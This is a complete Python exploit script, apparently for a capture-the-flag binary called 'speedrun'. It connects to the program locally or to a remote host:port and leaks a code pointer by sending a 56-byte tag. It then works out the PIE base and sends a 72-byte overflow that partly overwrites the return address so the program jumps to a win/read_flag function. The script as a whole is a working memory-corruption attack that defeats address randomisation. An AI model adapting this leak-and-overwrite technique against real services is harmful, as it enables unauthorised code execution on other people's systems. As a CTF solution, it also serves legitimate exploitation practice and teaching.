#!/usr/bin/env python3
import argparse
import socket
import struct
import subprocess
import sys
from pathlib import Path


DEFAULT_BINARY = Path(__file__).resolve().with_name("speedrun")
MAIN_OFFSET = 0x1532
WIN_OFFSET = 0x12A6
TAG_LEN = 56
RET_OFFSET = 72


class Tube:
    def __init__(self, proc=None, sock=None):
        self.proc = proc
        self.sock = sock

    def read_one(self) -> bytes:
        if self.sock:
            return self.sock.recv(1)
        return self.proc.stdout.read(1)

    def send(self, data: bytes) -> None:
        if self.sock:
            self.sock.sendall(data)
        else:
            self.proc.stdin.write(data)
            self.proc.stdin.flush()

    def read_until(self, marker: bytes) -> bytes:
        data = bytearray()
        while marker not in data:
            chunk = self.read_one()
            if not chunk:
                break
            data += chunk
        return bytes(data)

    def read_rest(self) -> bytes:
        if self.sock:
            self.sock.settimeout(2)
            data = bytearray()
            while True:
                try:
                    chunk = self.sock.recv(4096)
                    if not chunk:
                        break
                    data += chunk
                except socket.timeout:
                    break
            return bytes(data)

        out, _ = self.proc.communicate(timeout=3)
        return out


def connect(args: argparse.Namespace) -> Tube:
    if args.remote:
        host, port = args.remote.split(":", 1)
        sock = socket.create_connection((host, int(port)), timeout=5)
        return Tube(sock=sock)

    proc = subprocess.Popen(
        [str(args.binary)],
        stdin=subprocess.PIPE,
        stdout=subprocess.PIPE,
        stderr=subprocess.PIPE,
        cwd=args.binary.resolve().parent,
    )
    return Tube(proc=proc)


def parse_leak(data: bytes) -> int:
    marker = b"A" * TAG_LEN
    start = data.index(marker) + TAG_LEN
    leaked = data[start:start + 6]
    return int.from_bytes(leaked.ljust(8, b"\x00"), "little")


def main() -> None:
    parser = argparse.ArgumentParser(description="Exploit SpeedRun tutorial skip.")
    parser.add_argument("--binary", type=Path, default=DEFAULT_BINARY)
    parser.add_argument("--remote", help="Remote target as host:port")
    args = parser.parse_args()

    tube = connect(args)

    sys.stdout.buffer.write(tube.read_until(b"Enter your runner tag: "))
    tube.send(b"A" * TAG_LEN)

    leak_output = tube.read_until(b"> ")
    sys.stdout.buffer.write(leak_output)

    leaked_main = parse_leak(leak_output)
    pie_base = leaked_main - MAIN_OFFSET
    win_addr = pie_base + WIN_OFFSET

    print(f"[+] leaked main pointer: {leaked_main:#x}")
    print(f"[+] PIE base: {pie_base:#x}")
    print(f"[+] win/read_flag: {win_addr:#x}")

    payload = b"B" * RET_OFFSET + struct.pack("<H", win_addr & 0xffff)
    tube.send(payload)

    final_output = tube.read_rest()
    sys.stdout.buffer.write(final_output)


if __name__ == "__main__":
    main()
